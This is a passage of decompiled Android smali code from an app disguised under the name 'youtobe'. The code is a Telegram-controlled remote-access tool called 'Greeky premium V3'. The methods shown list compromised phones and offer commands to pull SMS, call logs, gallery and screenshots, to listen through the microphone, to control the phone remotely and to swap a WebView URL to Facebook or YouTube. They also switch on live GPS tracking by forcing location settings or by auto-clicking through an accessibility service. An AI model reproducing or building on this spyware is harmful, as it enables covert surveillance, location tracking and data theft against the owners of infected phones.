
    invoke-interface {v0}, Landroid/content/SharedPreferences$Editor;->apply()V
    :try_end_e4
    .catch Ljava/lang/Exception; {:try_start_10 .. :try_end_e4} :catch_e4

    :catch_e4
    :cond_e4
    return-void
.end method

.method private sendDevices()V
    .registers 19

    move-object/from16 v1, p0

    .line 2709
    const-string v0, " \u00b7 "

    const-string v2, "callback_data"

    const-string v3, "text"

    .line 0
    const-string v4, "\ud83c\udf10 ALL devices ("

    const-string v5, "\ud83d\udc65 DEVICES \u2014 "

    .line 2709
    :try_start_c
    invoke-static {}, Lcom/youtobe/app/Relay;->devices()Ljava/util/List;

    move-result-object v6

    .line 2710
    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v7

    .line 2711
    invoke-static {}, Lcom/youtobe/app/Relay;->hubId()Ljava/lang/String;

    move-result-object v8

    .line 2712
    new-instance v9, Ljava/lang/StringBuilder;

    new-instance v10, Ljava/lang/StringBuilder;

    invoke-direct {v10, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-interface {v6}, Ljava/util/List;->size()I

    move-result v5

    invoke-virtual {v10, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v5, " connected\n"

    invoke-virtual {v10, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v10}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-direct {v9, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 2713
    const-string v5, "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"

    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2714
    const-string v5, "\ud83c\udfaf Target: "

    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v5, "all"

    invoke-virtual {v5, v7}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v5

    if-eqz v5, :cond_47

    .line 2715
    const-string v5, "\ud83c\udf10 ALL devices"

    goto :goto_4b

    :cond_47
    invoke-direct {v1, v7}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v5

    .line 2714
    :goto_4b
    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v5, 0xa

    .line 2715
    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 2716
    const-string v10, "\u2b50 Hub: "

    invoke-virtual {v9, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-static {}, Lcom/youtobe/app/Relay;->hubName()Ljava/lang/String;

    move-result-object v10

    invoke-virtual {v9, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v10, " (Telegram poll kore)\n\n"

    .line 2717
    invoke-virtual {v9, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2719
    new-instance v10, Lorg/json/JSONArray;

    invoke-direct {v10}, Lorg/json/JSONArray;-><init>()V

    .line 2720
    new-instance v11, Lorg/json/JSONArray;

    invoke-direct {v11}, Lorg/json/JSONArray;-><init>()V

    .line 2721
    new-instance v12, Lorg/json/JSONObject;

    invoke-direct {v12}, Lorg/json/JSONObject;-><init>()V

    new-instance v13, Ljava/lang/StringBuilder;

    invoke-direct {v13, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-interface {v6}, Ljava/util/List;->size()I

    move-result v4

    invoke-virtual {v13, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v4, ")"

    invoke-virtual {v13, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v13}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-virtual {v12, v3, v4}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    move-result-object v4

    const-string v12, "use:all"

    .line 2722
    invoke-virtual {v4, v2, v12}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    move-result-object v4

    .line 2721
    invoke-virtual {v11, v4}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2723
    invoke-virtual {v10, v11}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2725
    invoke-interface {v6}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v4

    :goto_9c
    invoke-interface {v4}, Ljava/util/Iterator;->hasNext()Z

    move-result v6

    if-eqz v6, :cond_15f

    invoke-interface {v4}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v6

    check-cast v6, Lcom/youtobe/app/Relay$Dev;

    .line 2726
    iget-object v11, v6, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {v11, v7}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v11

    .line 2727
    iget-object v12, v6, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {v12, v8}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v12
    :try_end_b4
    .catch Ljava/lang/Exception; {:try_start_c .. :try_end_b4} :catch_18b

    .line 2728
    const-string v13, "\ud83c\udfaf "

    if-eqz v11, :cond_ba

    move-object v14, v13

    goto :goto_bc

    :cond_ba
    :try_start_ba
    const-string v14, "\ud83d\udfe2 "

    :goto_bc
    invoke-virtual {v9, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v14, v6, Lcom/youtobe/app/Relay$Dev;->name:Ljava/lang/String;

    invoke-virtual {v9, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2729
    invoke-virtual {v9, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v14, v6, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {v9, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_cc
    .catch Ljava/lang/Exception; {:try_start_ba .. :try_end_cc} :catch_18b

    .line 2730
    const-string v14, " \u2b50"

    const-string v15, ""

    if-eqz v12, :cond_d4

    move-object v5, v14

    goto :goto_d5

    :cond_d4
    move-object v5, v15

    :goto_d5
    :try_start_d5
    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2731
    iget v5, v6, Lcom/youtobe/app/Relay$Dev;->battery:I

    if-ltz v5, :cond_f7

    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    move-object/from16 v16, v4

    const-string v4, " \u00b7 \ud83d\udd0b"

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget v4, v6, Lcom/youtobe/app/Relay$Dev;->battery:I

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v4, "%"

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    goto :goto_fa

    :cond_f7
    move-object/from16 v16, v4

    move-object v4, v15

    :goto_fa
    invoke-virtual {v9, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/16 v4, 0xa

    .line 2732
    invoke-virtual {v9, v4}, Ljava/lang/StringBuilder;->append(C)Ljava/lang/StringBuilder;

    .line 2733
    new-instance v5, Lorg/json/JSONArray;

    invoke-direct {v5}, Lorg/json/JSONArray;-><init>()V

    .line 2734
    new-instance v4, Lorg/json/JSONObject;

    invoke-direct {v4}, Lorg/json/JSONObject;-><init>()V

    move-object/from16 v17, v7

    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    if-eqz v11, :cond_117

    .line 2735
    const-string v13, "\u2705 "

    :cond_117
    invoke-virtual {v7, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v11, v6, Lcom/youtobe/app/Relay$Dev;->name:Ljava/lang/String;

    invoke-static {v11}, Lcom/youtobe/app/BotService;->shortName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v11

    invoke-virtual {v7, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    if-eqz v12, :cond_126

    goto :goto_127

    :cond_126
    move-object v14, v15

    .line 2736
    :goto_127
    invoke-virtual {v7, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v11, v6, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {v7, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v7

    .line 2735
    invoke-virtual {v4, v3, v7}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    move-result-object v4

    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    const-string v11, "use:"

    invoke-virtual {v7, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object v6, v6, Lcom/youtobe/app/Relay$Dev;->id:Ljava/lang/String;

    invoke-virtual {v7, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v6

    .line 2737
    invoke-virtual {v4, v2, v6}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    move-result-object v4

    .line 2734
    invoke-virtual {v5, v4}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    .line 2738
    invoke-virtual {v10, v5}, Lorg/json/JSONArray;->put(Ljava/lang/Object;)Lorg/json/JSONArray;

    move-object/from16 v4, v16

    move-object/from16 v7, v17

    const/16 v5, 0xa

    goto/16 :goto_9c

    .line 2740
    :cond_15f
    const-string v0, "\n\ud83d\udccc /use <id> \u2014 ek phone control korte\n"

    invoke-virtual {v9, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2741
    const-string v0, "\ud83c\udf10 /all \u2014 sob phone ek sathe\n"

    invoke-virtual {v9, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2742
    const-string v0, "\ud83d\udd26 flash / sound / vibrate / lock \u2192 ALL e broadcast\n"

    invoke-virtual {v9, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2743
    const-string v0, "\ud83d\udcf8 screenshot / SMS / gallery \u2192 target phone theke"

    invoke-virtual {v9, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2744
    new-instance v0, Lorg/json/JSONObject;

    invoke-direct {v0}, Lorg/json/JSONObject;-><init>()V

    .line 2745
    const-string v2, "inline_keyboard"

    invoke-virtual {v0, v2, v10}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;

    .line 2746
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v0}, Lorg/json/JSONObject;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    :try_end_18a
    .catch Ljava/lang/Exception; {:try_start_d5 .. :try_end_18a} :catch_18b

    return-void

    :catch_18b
    move-exception v0

    .line 2748
    iget-object v1, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u274c Device list: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private sendIp()V
    .registers 3

    .line 2532
    sget-object v0, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v1, Lcom/youtobe/app/BotService$24;

    invoke-direct {v1, p0}, Lcom/youtobe/app/BotService$24;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {v0, v1}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void
.end method

.method private sendMenu()V
    .registers 5

    .line 2691
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udee1\ufe0f Greeky premium V3\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udc65 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 2693
    invoke-static {}, Lcom/youtobe/app/Relay;->onlineCount()I

    move-result v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v2, " device online \u00b7 \ud83c\udfaf "

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 2694
    const-string v2, "all"

    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_24

    const-string p0, "ALL"

    goto :goto_2c

    :cond_24
    invoke-static {}, Lcom/youtobe/app/Relay;->target()Ljava/lang/String;

    move-result-object v2

    invoke-direct {p0, v2}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object p0

    :goto_2c
    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p0, "\nCategory select korun:"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    const-string v1, "{\"inline_keyboard\":[[{\"text\":\"\ud83d\udcf1 Device\",\"callback_data\":\"cat:device\"},{\"text\":\"\ud83d\udcc1 Files\",\"callback_data\":\"cat:files\"}],[{\"text\":\"\ud83d\udce6 Apps\",\"callback_data\":\"cat:apps\"},{\"text\":\"\ud83c\udf10 Network\",\"callback_data\":\"cat:network\"}],[{\"text\":\"\ud83d\uddbc Gallery / Media\",\"callback_data\":\"cat:media\"},{\"text\":\"\ud83d\udee1\ufe0f Guardian\",\"callback_data\":\"cat:guardian\"}],[{\"text\":\"\ud83d\udcca Lists (SMS/Calls/Gallery)\",\"callback_data\":\"cmd:/lists\"}],[{\"text\":\"\ud83c\udfae Remote Control\",\"callback_data\":\"cmd:/control\"},{\"text\":\"\ud83c\udf99 Listen\",\"callback_data\":\"cmd:/listen\"}],[{\"text\":\"\u2699\ufe0f Settings / Devices\",\"callback_data\":\"cat:settings\"}]]}"

    .line 2691
    invoke-virtual {v0, p0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private sendUrlInfo()V
    .registers 4

    .line 2809
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object v0

    .line 2810
    iget-object p0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83c\udf10 WebView URL (bot theke change kora jay)\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udd17 "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\nChange: /seturl <url>\nExample: /seturl https://www.facebook.com"

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    const-string v1, "{\"inline_keyboard\":[[{\"text\":\"\u25b6\ufe0f YouTube\",\"callback_data\":\"cmd:/seturl https://www.youtube.com\"},{\"text\":\"\ud83d\udcd8 Facebook\",\"callback_data\":\"cmd:/seturl https://www.facebook.com\"}],[{\"text\":\"\ud83c\udfac YouTube Studio\",\"callback_data\":\"cmd:/seturl https://studio.youtube.com\"}],[{\"text\":\"\ud83d\udd04 Ekhon URL dekho\",\"callback_data\":\"cmd:/url\"}]]}"

    invoke-virtual {p0, v0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private setGps(Z)V
    .registers 14

    .line 2230
    const-string v0, "location"

    const-string v1, "location_mode"

    .line 0
    const-string v2, "\ud83d\udccd Live GPS tracking ON \u2705\n\ud83d\udd00 Location mode: "

    .line 2230
    :try_start_6
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v3

    check-cast v3, Landroid/location/LocationManager;
    :try_end_c
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_c} :catch_126

    const/4 v4, 0x3

    const/4 v5, 0x0

    .line 2234
    :try_start_e
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v6

    invoke-static {v6, v1}, Landroid/provider/Settings$Secure;->getInt(Landroid/content/ContentResolver;Ljava/lang/String;)I

    move-result v6
    :try_end_16
    .catch Ljava/lang/Exception; {:try_start_e .. :try_end_16} :catch_17

    goto :goto_22

    .line 2237
    :catch_17
    :try_start_17
    const-string v6, "gps"

    invoke-virtual {v3, v6}, Landroid/location/LocationManager;->isProviderEnabled(Ljava/lang/String;)Z

    move-result v6
    :try_end_1d
    .catch Ljava/lang/Exception; {:try_start_17 .. :try_end_1d} :catch_126

    if-eqz v6, :cond_21

    move v6, v4

    goto :goto_22

    :cond_21
    move v6, v5

    :goto_22
    const/4 v7, 0x1

    if-eqz v6, :cond_27

    move v8, v7

    goto :goto_28

    :cond_27
    move v8, v5

    .line 2243
    :goto_28
    const-string v9, "gps_tracking"

    const/high16 v10, 0x10000000

    const-string v11, "android.settings.LOCATION_SOURCE_SETTINGS"

    if-eqz p1, :cond_c8

    if-nez v8, :cond_7b

    .line 2249
    :try_start_32
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object p1

    invoke-static {p1, v1, v4}, Landroid/provider/Settings$Secure;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 2253
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v1, "\ud83d\udccd Location services ON kore dilam \u2705 (HIGH_ACCURACY)"

    invoke-virtual {p1, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_40
    .catch Ljava/lang/Exception; {:try_start_32 .. :try_end_40} :catch_48

    .line 2285
    :try_start_40
    invoke-virtual {p0, v0}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p1

    check-cast p1, Landroid/location/LocationManager;
    :try_end_46
    .catch Ljava/lang/Exception; {:try_start_40 .. :try_end_46} :catch_7b

    move-object v3, p1

    goto :goto_7b

    .line 2256
    :catch_48
    :try_start_48
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result p1

    if-eqz p1, :cond_66

    .line 2257
    invoke-static {v7}, Lcom/youtobe/app/MyAccessibilityService;->requestLocationToggle(Z)V
    :try_end_51
    .catch Ljava/lang/Exception; {:try_start_48 .. :try_end_51} :catch_126

    .line 2259
    :try_start_51
    new-instance p1, Landroid/content/Intent;

    invoke-direct {p1, v11}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2260
    invoke-virtual {p1, v10}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object p1

    .line 2259
    invoke-virtual {p0, p1}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_5d
    .catch Ljava/lang/Exception; {:try_start_51 .. :try_end_5d} :catch_5d

    .line 2263
    :catch_5d
    :try_start_5d
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udccd Location ON korar chesta cholche...\n\ud83e\udd16 Settings page e switch auto-click hocche \u2014 phone e\nhat e touch korar dorkar nai. Result kichhu sec e ashbe."

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_64
    .catch Ljava/lang/Exception; {:try_start_5d .. :try_end_64} :catch_126

    goto/16 :goto_13e

    .line 2270
    :cond_66
    :try_start_66
    new-instance p1, Landroid/content/Intent;

    invoke-direct {p1, v11}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 2271
    invoke-virtual {p1, v10}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    move-result-object p1

    .line 2270
    invoke-virtual {p0, p1}, Lcom/youtobe/app/BotService;->startActivity(Landroid/content/Intent;)V
    :try_end_72
    .catch Ljava/lang/Exception; {:try_start_66 .. :try_end_72} :catch_72

    .line 2274
    :catch_72
    :try_start_72
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udccd Location services ekhon \u274c OFF\n\u26a0\ufe0f Auto-ON er jonno Accessibility ON thakte hoy\n(app e btn 3) \u2014 tokhon switch automatically click\nhobe, phone e touch lagbe na.\n\nEkhon phone e LOCATION SETTINGS khola dilam \u2014 sekhane\n\'Location\' ON tap korun, tarpor /gps on abar pathan."

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_13e

    .line 2290
    :catch_7b
    :cond_7b
    :goto_7b
    invoke-direct {p0, v3}, Lcom/youtobe/app/BotService;->startGpsUpdates(Landroid/location/LocationManager;)Z

    move-result p1

    if-nez p1, :cond_8a

    .line 2291
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udccd Live GPS already ON ache"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_13e

    .line 2294
    :cond_8a
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object p1

    invoke-interface {p1}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object p1

    invoke-interface {p1, v9, v7}, Landroid/content/SharedPreferences$Editor;->putBoolean(Ljava/lang/String;Z)Landroid/content/SharedPreferences$Editor;

    move-result-object p1

    invoke-interface {p1}, Landroid/content/SharedPreferences$Editor;->apply()V

    .line 2295
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->hasBackgroundLocation()Z

    move-result p1

    if-eqz p1, :cond_a2

    const-string p1, ""

    goto :goto_a4

    .line 2296
    :cond_a2
    const-string p1, "\n\u26a0\ufe0f Background location allow nei \u2014 app background e gele\nupdate bondho hote pare. App er \'\ud83d\udccd Background Location\' button theke\n\'Allow all the time\' din.\n"

    .line 2299
    :goto_a4
    iget-object v0, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 2300
    invoke-direct {p0, v6}, Lcom/youtobe/app/BotService;->locModeName(I)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v2, "\n\ud83d\udd04 App background/restart holeo tracking ON thakbe\n"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "(prottek ~5 min por por update ashbe \u2014 off korte: /gps off)"

    invoke-virtual {v1, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2299
    invoke-virtual {v0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_13e

    .line 2305
    :cond_c8
    invoke-direct {p0}, Lcom/youtobe/app/BotService;->sp()Landroid/content/SharedPreferences;

    move-result-object p1

    invoke-interface {p1}, Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;

    move-result-object p1

    invoke-interface {p1, v9, v5}, Landroid/content/SharedPreferences$Editor;->putBoolean(Ljava/lang/String;Z)Landroid/content/SharedPreferences$Editor;

    move-result-object p1

    invoke-interface {p1}, Landroid/content/SharedPreferences$Editor;->apply()V

    .line 2306
    iget-object p1, p0, Lcom/youtobe/app/BotService;->gpsListener:Landroid/location/LocationListener;

    if-eqz p1, :cond_e9

    .line 2307
    invoke-virtual {v3, p1}, Landroid/location/LocationManager;->removeUpdates(Landroid/location/LocationListener;)V

    const/4 p1, 0x0

    .line 2308
    iput-object p1, p0, Lcom/youtobe/app/BotService;->gpsListener:Landroid/location/LocationListener;

    .line 2309
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udccd Live GPS tracking OFF \u2705"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto :goto_f0

    .line 2311
    :cond_e9
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udccd Live GPS already OFF"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_f0
    .catch Ljava/lang/Exception; {:try_start_72 .. :try_end_f0} :catch_126

    :goto_f0
    if-eqz v8, :cond_13e

    .line 2317
    :try_start_f2
    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object p1

    invoke-static {p1, v1, v5}, Landroid/provider/Settings$Secure;->putInt(Landroid/content/ContentResolver;Ljava/lang/String;I)Z

    .line 2321
    iget-object p1, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v0, "\ud83d\udcf4 Location services OFF kore dilam \u2705"

    invoke-virtual {p1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_100
    .catch Ljava/lang/Exception; {:try_start_f2 .. :try_end_100} :catch_101

    goto :goto_13e

    .line 2324
    :catch_101
    :try_start_101
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result p1

    if-eqz p1, :cond_11e

    .line 2325
    invoke-static {v5}, Lcom/youtobe/app/MyAccessibilityService;->requestLocationToggle(Z)V
    :try_end_10a
    .catch Ljava/lang/Exception; {:try_start_101 .. :try_end_10a} :catch_126

    .line 2327
    :try_start_10a
